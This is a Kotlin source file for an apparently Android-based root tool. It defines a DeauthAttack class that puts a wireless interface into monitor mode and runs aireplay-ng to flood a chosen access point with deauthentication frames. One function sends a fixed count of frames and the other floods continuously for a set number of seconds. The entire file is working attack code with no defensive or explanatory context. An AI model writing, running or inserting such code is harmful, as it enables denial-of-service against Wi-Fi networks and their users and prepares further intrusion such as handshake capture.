package ai.recon.wifi.root

class DeauthAttack(private val iface: String = "wlan0") {

    fun deauth(bssid: String, channel: Int, count: Int = 10): String {
        RootShell.execute("ip link set $iface down")
        RootShell.execute("iw dev $iface set type monitor")
        RootShell.execute("ip link set $iface up")
        Thread.sleep(500)

        RootShell.execute("iw dev $iface set channel $channel")
        Thread.sleep(300)

        val result = RootShell.execute(
            "aireplay-ng --deauth $count -a $bssid $iface"
        )

        RootShell.execute("ip link set $iface down")
        RootShell.execute("iw dev $iface set type managed")
        RootShell.execute("ip link set $iface up")

        return result
    }

    fun deauthAll(bssid: String, channel: Int, durationSec: Int = 30): String {
        RootShell.execute("ip link set $iface down")
        RootShell.execute("iw dev $iface set type monitor")
        RootShell.execute("ip link set $iface up")
        Thread.sleep(500)

        RootShell.execute("iw dev $iface set channel $channel")
        Thread.sleep(300)

        val result = RootShell.execute(
            "timeout ${durationSec}s aireplay-ng --deauth 0 -a $bssid $iface"
        )

        RootShell.execute("ip link set $iface down")
        RootShell.execute("iw dev $iface set type managed")
        RootShell.execute("ip link set $iface up")

        return result
    }
}
